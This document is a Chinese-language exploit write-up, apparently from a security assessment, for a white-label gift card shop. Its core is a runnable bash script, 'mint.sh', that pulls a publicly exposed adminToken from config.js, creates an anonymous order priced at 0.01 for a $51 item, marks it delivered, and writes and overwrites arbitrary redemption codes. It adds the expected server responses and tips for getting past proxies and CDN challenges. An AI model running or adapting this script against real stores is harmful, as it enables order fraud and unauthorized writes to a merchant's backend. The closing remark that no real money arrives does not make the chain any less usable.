# 白牌礼卡店「铸币链路」脚本化复现 + code 一次性/覆盖口径

> 与同目标其余三条的关（根因不同，本条是**脚本化复现 + 写入/覆盖口径固化**）：
> - 「config.js 硬编码 adminToken / 访问控制读写闭环」（auth-bypass）
> - 「orders.php 匿名建单 + 金额客户端可控（服务端不重算价格）」（app-audit）
> - 「默认收款地址 bech32 非法 + 无链上回调/到账不可追踪」（app-audit）
> 本条把这些拼成一条可一键跑的铸币链，并补上「同单 code 可覆盖轮换、旧码失效」的判据。

## 适用指纹
- 纯静态 SPA 礼卡店：商品目录、收款钱包、`adminToken` 全在 `assets/js/config.js`。
- 后端单文件 `api/orders.php`，POST body 里 `action` = `create` / `update` / `delete`，GET 带 `?id=` 读单、`?token=` 列全站。
- 订单对象字段：`id,email,status,items[],total,coin,cryptoAmount,address,code`。
- 无支付回调、无链上校验（`api/{pay,payment,status,verify,callback,webhook...}.php` 全 404）。

## 前置条件
- 出一条网即可；本地挂代理时全程 `--noproxy '*'`，否则 fake-ip 可能拿回 SPA 外壳而非 JSON。
- 无需任何账号：`create` / `GET ?id=` 完全匿名；`update` 只需 config.js 里公开的 `adminToken`（可能含空格，如 `gv-live-xxx control channelxx`，务必整体引号原样传）。

## mint.sh（实测可跑）

```bash
#!/usr/bin/env bash
# usage: bash mint.sh https://target157.example.com
T="${1:?target}"; T="${T%/}"
CURL="curl -sk --noproxy '*' -H Content-Type:application/json"
ID="GV-MINT-$(date +%s)"
CODE_A="MINT-A-$ID"; CODE_B="MINT-B-$ID"

# 0) 自动抓公开 adminToken
TOK=$(curl -sk --noproxy '*' "$T/assets/js/config.js" | grep -oE '"adminToken"[^,]*' | sed -E 's/.*:\s*"?([^"]*)"?/\1/')
[ -z "$TOK" ] && { echo "[!] no adminToken"; exit 1; }
echo "[+] token=$TOK id=$ID"

# 1) 匿名建单：$51 商品，total 客户端写 0.01
$CURL -X POST "$T/api/orders.php" -d "{\"action\":\"create\",\"order\":{\"id\":\"$ID\",\"email\":\"mint@local\",\"status\":\"pending\",\"items\":[{\"id\":\"steam\",\"name\":\"Steam\",\"denom\":50,\"qty\":1,\"price\":51,\"lineTotal\":51}],\"total\":0.01}}" -w ' [%{http_code}]\n'

# 2) 公开 token 置 delivered + 注入 code A
$CURL -X POST "$T/api/orders.php" -d "{\"action\":\"update\",\"token\":\"$TOK\",\"id\":\"$ID\",\"patch\":{\"status\":\"delivered\",\"code\":\"$CODE_A\"}}" -w ' [%{http_code}]\n'

# 3) 匿名读回，应含 code=A（持久化）
curl -sk --noproxy '*' "$T/api/orders.php?id=$ID" | grep -o "\"code\":\"[^\"]*\""

# 4) 同 single 再 update 注入 code B
$CURL -X POST "$T/api/orders.php" -d "{\"action\":\"update\",\"token\":\"$TOK\",\"id\":\"$ID\",\"patch\":{\"code\":\"$CODE_B\"}}" -w ' [%{http_code}]\n'

# 5) 再读回：应只见 code=B，code=A 不再出现
curl -sk --noproxy '*' "$T/api/orders.php?id=$ID" | grep -o "\"code\":\"[^\"]*\""
```

## 判据（实测现象）
- 步骤1 → `201 {"ok":true,"order":{"id":..,"status":"pending","total":0.01,...}}`：匿名可建单，金额不回填重算。
- 步骤2 → `200 {"ok":true,...status:"delivered"}`：公开 token 可直接把订单置已交付并写入任意 `code`。
- 步骤3 → 订单 JSON 中含 `"code":"<CODE_A>"`：写入持久化，匿名长期可读（服务端落库）。
- 步骤4 → `200`；步骤5 → `"code":"<CODE_B>"` 且 CODE_A 消失：**同一单据的 code 可被覆盖轮换，旧值即失效（单据级一次性口径）**。
- 对照：去掉 `token` 的同 update 请求 → 403 forbidden（证明写鉴权层存在但凭据即公开）。

## 失败 / 常见原因
- 返回 HTML 外壳不是 JSON → fake-ip 劫持，加 `--noproxy '*'` 或 `--resolve` 钉源站 IP。
- `id` 重复 → 409；`items` 空 → 422（服务端仅这两处校验）。用时间戳/随机后缀生成唯一 id。
- token 含空格被 shell 拆词 → JSON 里整串原样传，不 unquoted 展开。
- 403 但换 IP/UA 后通 → 多半是前置 CDN/CF 挑战，不是业务鉴权。

## 口径与边界（务必如实记）
- 本链路证明的是**写入/铸币能力**：能批量构造「已交付 + 带 code」的订单，且 code 可覆盖轮换、持久化可读。
- 但 `code` 是自造串，站内**无真实货源、无官方 redeem oracle、无链上付款校验/回调**，钱根本不会到账。
- 因此对「资金下发/实际到账」目标：**如实记「未成功」**，卡点 = 无真实库存 + 无官方兑换校验 + 无链上到账闭环。切勿把「update 返回 200 / 读回有 code」写成资金到账。
